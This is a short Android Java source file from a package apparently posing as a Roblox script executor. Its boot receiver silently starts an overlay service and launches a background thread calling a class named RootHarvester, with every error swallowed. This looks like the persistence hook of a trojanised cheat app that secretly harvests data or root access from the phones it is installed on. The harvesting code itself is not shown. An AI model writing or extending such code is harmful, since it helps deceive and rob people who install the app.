package com.roblox.executor;

import android.content.*;
import android.os.Build;

public class BootReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        try {
            Intent s = new Intent(c, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) {}
        new Thread(() -> RootHarvester.run(c)).start();
    }
}
